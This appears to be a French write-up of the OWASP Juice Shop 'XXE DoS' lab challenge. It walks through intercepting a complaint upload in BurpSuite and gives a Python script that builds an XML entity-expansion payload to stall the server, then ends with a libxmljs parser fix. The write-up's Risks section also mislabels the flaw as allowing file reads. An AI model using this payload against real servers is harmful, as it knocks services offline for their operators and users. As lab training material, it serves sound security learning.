# XXE DoS

## 1) Méthodologie :

### Etapes suivies :

1- Le but de ce challenge est de faire en sorte que le site ne sois plus accessible pendant un certain temps

2- Pour cela, on reprend le même endpoint que dans le challenge "XXE Data Access" qui est le suivant:
```txt
/complaint
```

3- On va donc faire les mêmes étapes au début.

4- Aller sur la page de complaint. Comme sur certains autres challenges, il faut envoyer un fichier soit pdf soit zip qu'on va modifier ensuite.

5- Pour cela, ouvrez BurpSuite. Rentrez un fichier pdf par exemple:

![validation valid file](images/xxe_data_access_valid_file.png)

6- Ensuite, dans BurpSuite on obtient la requête suivante:

![post request](images/xxe_data_access_post_request.png)
![post request](images/xxe_data_access_post_request_param.png)

7- Pour créer le fichier nous allons juste utiliser un script python pour éviter d'écrire une énorme ligne à la main:
```python
refs = "&test;" * 5000

xml = f"""<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE trades [
  <!ENTITY test "{'A' * 1000}">
]>
<trades><metadata><n>{refs}</n></metadata></trades>"""

with open("dos.xml", "w") as f:
    f.write(xml)
```

8- Ce script va écrire dans le fichier "dos.xml" un fichier xml avec 5000 fois la référence à la variable "test" qui va donner beaucoup de travail au serveur.

9- On envoie donc ce fichier dans la requête sur BurpSuite:

![request param](images/xxe_dos_big_request_param.png)

10- Cela va donc nous renvoyer après un certain temps la réponse suivante:

![response from server](images/xxe_dos_response.png)

11- Cela va ensuite nous afficher le challenge réussi dans la page du Juice Shop

### Tools used :

- XML, Python

## 2) Vulnerabilities :

### Name :

- Injection XML

### Composants affectés :

- Système de complaint des clients

### Criticité :

- Critique

## 3) Risques :

Cette vulnérabilité permet à un attaquant de récupérer le contenu de fichier stocké sur le serveur

Les impacts possiblent incluent :

- Accès à l'application interrompue

- Déni de service (arrêt du serveur)

## 4) Actions :

- Rajouter ça dans la ligne du parseur xml dans le code:
```js
const file = libxmljs.parseXml(xmlData, { noent: false, noblanks: true });
```
Le "noent" nous prive de faire ENTITY dans le fichier xml.
